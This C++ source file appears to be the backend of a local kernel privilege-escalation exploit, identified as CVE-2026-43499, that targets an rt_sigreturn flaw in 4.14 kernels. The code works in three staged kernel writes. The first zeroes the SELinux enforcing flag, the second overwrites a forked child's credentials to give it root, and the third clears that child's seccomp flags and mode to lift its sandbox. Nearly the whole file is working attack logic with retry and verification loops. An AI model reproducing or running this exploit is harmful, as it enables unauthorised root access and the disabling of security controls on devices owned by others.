/*
 * LSPrivilege — CVE-2026-43499 backend for the 4.14 rt_sigreturn primitive.
 *
 * W1 opens the channel and clears the SELinux enforcing flag; the session
 * script restores Enforcing after the Magisk policy load. W2 edits the rooted
 * child's credential fields through the channel. W3 clears TIF_SECCOMP and
 * seccomp.mode when the entry point carries a filter. The handoff stays in the
 * unchanged root_child frontend.
 */

#include "session/backend/cve_2026_43499_sigreturn_backend.hpp"

#include "session/backend/backend_steps.hpp"

#include "session/backend/retry_stage.hpp"

#include "attack/ops.hpp"
#include "common.h"
#include "kernel/runtime_struct_offsets.h"
#include "kernel/target.h"
#include "route/route_api.hpp"
#include "route/route_policy.hpp"
#include "session/handoff_probe.hpp"
#include "session/victim_process.hpp"
#include "support/decls.hpp"
#include "support/fatal_error.hpp"
#include "support/native_resource.hpp"
#include "support/run_state.hpp"

#include <unistd.h>

#include <cstdint>
#include <optional>

namespace lsprivilege::session::backend {
    namespace {
        template <class M>
        Status retry_write_stage(ExploitSession &session, const char *stage,
                                 uintptr_t target, memory::WriteMode mode,
                                 uint32_t attempts, useconds_t settle_usec,
                                 write_stage_verify_fn verify, void *context,
                                 int32_t leaf) {
            if (!route::sigreturn_is_kernel_address(target)) {
                pr_warning("%s: target 0x%016zx is outside the direct map, not "
                           "attempting\n", stage, target);
                return false;
            }
            const memory::WriteRequest request =
                    memory::WriteRequest::make(target, mode, leaf != 0);
            const RetryPolicy policy{
                .attempts = attempts,
                .settle_usec = settle_usec,
                .write_backoff_usec = 100000,
                .verify_backoff_usec = 50000,
                .pre_verify = true,
                .failure_reason = "route failed",
            };
            return retry_stage(
                policy, stage,
                [&](uint32_t attempt) {
                    if (attempt == 1) attack::slab_drain();
                    return Cve2026_43499SigreturnPolicy::template attack_write<M>(
                            session, request, stage);
                },
                [&] { return verify(context) != 0; });
        }

        template <class M>
        StageResult w1(ExploitSession &session) {
            const profile::kernel_offsets *values = session.profile.values();
            if (!values) return StageResult::Failed;
            const bool already_permissive = attack::check_selinux_off() != 0;
            if (already_permissive) pr_success("SELinux already permissive\n");
            /* The channel bootstrap is the first write; run it even when the
             * flag is already clear so W2/W3 have a channel to use. */
            const Status ok = retry_write_stage<M>(
                session, "W1: SELinux",
                route::sigreturn_image_address(values->offsets.selinux_enforcing),
                memory::WriteMode::Zero, already_permissive ? 1 : session.profile.w1_attempts(),
                session.profile.w1_settle_us(), victim::verify_selinux_stage,
                nullptr, 0);
            if (!ok) {
                pr_warning("Write 1 failed\n");
                return StageResult::Failed;
            }
            return StageResult::Continue;
        }

        template <class M>
        bool w2(ExploitSession &session, VictimChain &chain,
                uintptr_t &child_task_out) {
            victim::VictimContext &pipes = session.victim;
            const std::optional<victim::VictimSpawn> spawned =
                    victim::spawn_victim(pipes);
            if (!spawned) {
                pr_warning("fork failed\n");
                return false;
            }
            const uintptr_t child_task = route::sigreturn_find_task(pipes.child());
            if (!child_task) {
                pr_warning("channel task walk did not find child pid=%d\n",
                           pipes.child());
                const pid_t unrooted = pipes.release_child();
                if (unrooted > 0) {
                    kill(-unrooted, SIGKILL);
                    waitpid(unrooted, nullptr, 0);
                }
                return false;
            }
            pr_info("child_pid=%d child_task=0x%016zx\n", pipes.child(), child_task);
            victim::w2_stage_context context{.pipes = pipes};
            const Status ok = retry_write_stage<M>(
                session, "W2: cred",
                child_task + profile::task_cred_off(),
                memory::WriteMode::Credential, session.profile.w2_attempts(),
                session.profile.w2_settle_us(), victim::verify_w2_stage,
                &context, 0);
            if (!ok) {
                write(pipes.cmd_write.get(), "X", 1);
                pipes.cmd_write.reset();
                pipes.uid_read.reset();
                pr_warning("W2 failed after %u rounds\n",
                           session.profile.w2_attempts());
                waitpid(pipes.child(), nullptr, WNOHANG);
                return false;
            }
            chain.ever_rooted = 1;
            chain.child_alive = 1;
            child_task_out = child_task;
            return true;
        }

        template <class M>
        bool w3(ExploitSession &session, VictimChain &chain,
                uintptr_t child_task) {
            victim::VictimContext &pipes = session.victim;
            if (!attack::process_has_seccomp()) {
                pr_success("no app seccomp filter (adb/shell flow); skipping W3\n");
                chain.seccomp_ok = 1;
                return true;
            }
            victim::w2_stage_context context{.pipes = pipes};
            const uintptr_t flags_target =
                    child_task + kernel::TASK_THREAD_INFO_FLAGS_OFF;
            const uintptr_t mode_target =
                    child_task + profile::task_seccomp_off();
            const memory::WriteRequest flags_request = memory::WriteRequest::make(
                flags_target, memory::WriteMode::Zero, 1);
            const memory::WriteRequest mode_request = memory::WriteRequest::make(
                mode_target, memory::WriteMode::Zero, 1);
            for (uint32_t attempt = 1; attempt <= session.profile.w3_attempts();
                 attempt++) {
                pr_info("W3: TIF_SECCOMP+mode attempt %u/%u\n", attempt,
                        session.profile.w3_attempts());
                if (attempt == 1) attack::slab_drain();
                const Status flags_ok = Cve2026_43499SigreturnPolicy::attack_write<M>(
                    session, flags_request, "W3: TIF_SECCOMP");
                if (!flags_ok) {
                    usleep(100000);
                    continue;
                }
                usleep(session.profile.w3_settle_us());
                const Status mode_ok = Cve2026_43499SigreturnPolicy::attack_write<M>(
                    session, mode_request, "W3: seccomp mode");
                if (!mode_ok) {
                    usleep(100000);
                    continue;
                }
                usleep(session.profile.w3_settle_us());
                if (victim::verify_seccomp_probe_stage(&context)) {
                    chain.seccomp_ok = 1;
                    break;
                }
            }
            if (!chain.seccomp_ok) {
                pr_warning("W3 seccomp clear failed\n");
                return false;
            }
            pr_success("child seccomp fully bypassed (forked workers run "
                       "filter-free)\n");
            return true;
        }
    } // namespace

    StageResult Cve2026_43499SigreturnPolicy::run_setup(
        ExploitSession &session, const profile::kernel_offsets &decoded,
        const char *debug_dir, bool force_attack) {
        return run_common_setup(session, decoded, debug_dir, force_attack);
    }

    template <class M>
    Status Cve2026_43499SigreturnPolicy::attack_write(
        ExploitSession &session, const memory::WriteRequest &request,
        const char *desc) {
        static_assert(M::kind == route::RouteKind::SigreturnStack,
                      "the sigreturn backend drives only its own middleware");
        pr_info("=== %s === target=0x%016zx mode=%d leaf=%d\n", desc,
                request.target, static_cast<int32_t>(request.mode),
                !request.preserve_child);
        if (!route::sigreturn_is_kernel_address(request.target)) {
            pr_warning("  target is not a kernel address, not writing\n");
            return 0;
        }
        return route::sigreturn_attack_write(session, request);
    }

    template <class M>
    StageResult Cve2026_43499SigreturnPolicy::run(
        ExploitSession &session, const profile::kernel_offsets &decoded,
        const char *debug_dir, bool force_attack, VictimChain &chain) {
        switch (run_setup(session, decoded, debug_dir, force_attack)) {
            case StageResult::Failed:
                return StageResult::Failed;
            case StageResult::Done:
                return StageResult::Done;
            case StageResult::Continue:
                break;
        }
        if (!route::sigreturn_stack::sigreturn_prepare(session)) {
            return StageResult::Failed;
        }
        auto finalize = support::make_scope_exit([&session]() noexcept {
            route::sigreturn_stack::sigreturn_finalize(session);
        });
        if (!route::sigreturn_stack::sigreturn_write_handoff(session)) {
            return StageResult::Failed;
        }
        switch (w1<M>(session)) {
            case StageResult::Failed:
                return StageResult::Failed;
            case StageResult::Done:
                return StageResult::Done;
            case StageResult::Continue:
                break;
        }
        attack::slab_drain();
        attack::timer_mark("pre-W2 drain");
        uintptr_t child_task = 0;
        if (!w2<M>(session, chain, child_task)) return StageResult::Failed;
        attack::timer_mark("perf_find_task done");
        (void) w3<M>(session, chain, child_task);
        return StageResult::Continue;
    }

    template StageResult Cve2026_43499SigreturnPolicy::run<route::SigreturnPolicy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, bool,
        VictimChain &);

    template Status Cve2026_43499SigreturnPolicy::attack_write<route::SigreturnPolicy>(
        ExploitSession &, const memory::WriteRequest &, const char *);
} // namespace lsprivilege::session::backend
